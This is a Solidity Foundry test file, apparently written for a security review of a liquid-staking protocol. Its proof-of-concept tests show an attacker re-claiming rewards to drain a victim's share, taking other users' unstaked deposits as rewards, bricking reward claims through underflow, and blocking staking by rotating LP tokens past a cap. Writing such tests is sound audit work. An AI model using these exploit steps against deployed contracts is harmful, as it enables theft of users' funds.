pragma solidity ^0.8.13;

// SPDX-License-Identifier: MIT

import "forge-std/console.sol";
import { stdError } from "forge-std/Test.sol";
import { TestUtils, MockLiquidStakingManager, MockAccountManager } from "../utils/TestUtils.sol";
import { GiantMevAndFeesPool } from "../../contracts/liquid-staking/GiantMevAndFeesPool.sol";
import { LPToken } from "../../contracts/liquid-staking/LPToken.sol";
import { MockSavETHVault } from "../../contracts/testing/liquid-staking/MockSavETHVault.sol";
import { MockGiantSavETHVaultPool } from "../../contracts/testing/liquid-staking/MockGiantSavETHVaultPool.sol";

contract ReviewAVaultTest is TestUtils {
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address nodeRunnerA = address(0xA11CE);
    address nodeRunnerB = address(0xB0B);

    function setUp() public {
        vm.startPrank(accountFive);
        factory = createMockLSDNFactory();
        vm.stopPrank();
        manager = deployNewLiquidStakingNetwork(factory, admin, true, "LSDN");
        savETHVault = MockSavETHVault(address(manager.savETHVault()));
        stakingFundsVault = getStakingFundsVaultFromManager(manager);
    }

    /// knot four minted, its staking-funds LP split between attacker and victim (2 ETH each)
    function _mintKnotFourSplit(address a, address b) internal {
        registerSingleBLSPubKey(nodeRunnerA, blsPubKeyFour, accountFour);
        vm.deal(accountThree, 24 ether);
        depositIntoDefaultSavETHVault(accountThree, blsPubKeyFour, 24 ether);
        vm.deal(a, 2 ether);
        vm.deal(b, a == b ? 4 ether : 2 ether);
        depositIntoDefaultStakingFundsVault(a, blsPubKeyFour, 2 ether);
        depositIntoDefaultStakingFundsVault(b, blsPubKeyFour, 2 ether);
        stakeAndMintDerivativesSingleKey(blsPubKeyFour);
        vm.warp(block.timestamp + 1 hours);
    }

    function _send(address to, uint256 amt) internal {
        (bool ok,) = to.call{value: amt}("");
        assertTrue(ok);
    }

    /// A-02 (staking funds vault): `claimed = due` lets a holder claim the same rewards again
    function testA02_vaultRepeatedClaimDrains() public {
        _mintKnotFourSplit(attacker, victim);
        bytes[] memory keys = getBytesArrayFromBytes(blsPubKeyFour);
        assertEq(attacker.balance, 0);

        // two rounds of 1 ETH rewards: attacker fairly owed 1 ETH, victim 1 ETH
        _send(address(stakingFundsVault), 1 ether);
        vm.prank(attacker); stakingFundsVault.claimRewards(attacker, keys);
        _send(address(stakingFundsVault), 1 ether);
        vm.prank(attacker); stakingFundsVault.claimRewards(attacker, keys);
        assertEq(attacker.balance, 1 ether, "fair share");

        // no new rewards, claim again: pays 0.5 ETH more (taken from the victim's share)
        vm.prank(attacker); stakingFundsVault.claimRewards(attacker, keys);
        assertEq(attacker.balance, 1.5 ether, "re-claimed");
        vm.prank(attacker); stakingFundsVault.claimRewards(attacker, keys);
        assertEq(attacker.balance, 2 ether, "took the victim's entire share");
        assertEq(address(stakingFundsVault).balance, 0);

        // the victim cannot be paid
        vm.prank(victim);
        vm.expectRevert(bytes("Failed to transfer"));
        stakingFundsVault.claimRewards(victim, keys);
    }

    /// A-03: ETH deposited for a not-yet-staked knot is counted as rewards for LPs of already minted knots
    function testA03_newDepositsPaidOutAsRewards() public {
        _mintKnotFourSplit(attacker, attacker);   // attacker holds all 4 ETH of knot four LP
        bytes[] memory keys = getBytesArrayFromBytes(blsPubKeyFour);

        // a new knot is registered and a victim funds its staking-funds share
        registerSingleBLSPubKey(nodeRunnerB, blsPubKeyOne, accountFour);
        vm.deal(victim, 4 ether);
        depositIntoDefaultStakingFundsVault(victim, blsPubKeyOne, 4 ether);
        assertEq(address(stakingFundsVault).balance, 4 ether);

        // no MEV / fee rewards ever arrived, yet attacker claims the victim's principal
        vm.prank(attacker);
        stakingFundsVault.claimRewards(attacker, keys);
        assertEq(attacker.balance, 4 ether, "attacker took the deposit as 'rewards'");
        assertEq(address(stakingFundsVault).balance, 0);

        // victim can no longer withdraw the unstaked deposit
        vm.warp(block.timestamp + 1 hours);
        LPToken lp = stakingFundsVault.lpTokenForKnot(blsPubKeyOne);
        vm.prank(victim);
        vm.expectRevert(bytes("Transfer failed"));
        stakingFundsVault.burnLPForETH(lp, 4 ether);
    }

    /// A-03 (second impact, normal flow): once principal leaves the vault for staking, totalETHSeen > received and every
    /// reward path underflows
    function testA03b_vaultBrickedAfterSecondKnotStaked() public {
        _mintKnotFourSplit(attacker, victim);
        bytes[] memory keys = getBytesArrayFromBytes(blsPubKeyFour);

        // second knot funded by honest users and staked through the normal flow
        registerSingleBLSPubKey(nodeRunnerB, blsPubKeyOne, accountFour);
        vm.deal(accountThree, 24 ether);
        depositIntoDefaultSavETHVault(accountThree, blsPubKeyOne, 24 ether);
        vm.deal(accountTwo, 4 ether);
        depositIntoDefaultStakingFundsVault(accountTwo, blsPubKeyOne, 4 ether); // totalETHSeen now 4 ETH
        stakeSingleBlsPubKey(blsPubKeyOne);                                       // 4 ETH leaves the vault

        // real rewards arrive (less than the 4 ETH gap)
        _send(address(stakingFundsVault), 1 ether);

        vm.prank(victim);
        vm.expectRevert(stdError.arithmeticError);
        stakingFundsVault.claimRewards(victim, keys);

        // transfers of the LP token are blocked as well (beforeTokenTransfer -> updateAccumulatedETHPerLP)
        LPToken lp = stakingFundsVault.lpTokenForKnot(blsPubKeyFour);
        vm.prank(victim);
        vm.expectRevert(stdError.arithmeticError);
        lp.transfer(attacker, 1 ether);
    }

    /// A-06: rotateLPTokens caps the new token at 24 ether even in the staking funds vault (4 ether cap) so anyone with
    /// 0.001 ETH of LP can push a fully funded knot over 4 ETH and block its staking
    function testA06_rotationOverfundsStakingFundsKnot() public {
        registerSingleBLSPubKey(nodeRunnerA, blsPubKeyOne, accountFour);
        registerSingleBLSPubKey(nodeRunnerB, blsPubKeyTwo, accountFour);

        // knot two fully funded by honest users
        vm.deal(accountThree, 24 ether);
        depositIntoDefaultSavETHVault(accountThree, blsPubKeyTwo, 24 ether);
        vm.deal(victim, 4 ether);
        depositIntoDefaultStakingFundsVault(victim, blsPubKeyTwo, 4 ether);

        // attacker puts 0.001 ETH on knot one then rotates it into knot two
        vm.deal(attacker, 0.001 ether);
        depositIntoDefaultStakingFundsVault(attacker, blsPubKeyOne, 0.001 ether);
        vm.warp(block.timestamp + 31 minutes);
        LPToken lpOne = stakingFundsVault.lpTokenForKnot(blsPubKeyOne);
        LPToken lpTwo = stakingFundsVault.lpTokenForKnot(blsPubKeyTwo);
        vm.prank(attacker);
        stakingFundsVault.rotateLPTokens(lpOne, lpTwo, 0.001 ether);
        assertEq(lpTwo.totalSupply(), 4.001 ether, "over the 4 ETH per-validator cap");
        assertEq(stakingFundsVault.maxStakingAmountPerValidator(), 4 ether);

        // knot two can no longer be staked
        vm.expectRevert(bytes("DAO staking funds vault balance must be at least 4 ether"));
        stakeSingleBlsPubKey(blsPubKeyTwo);
    }
}
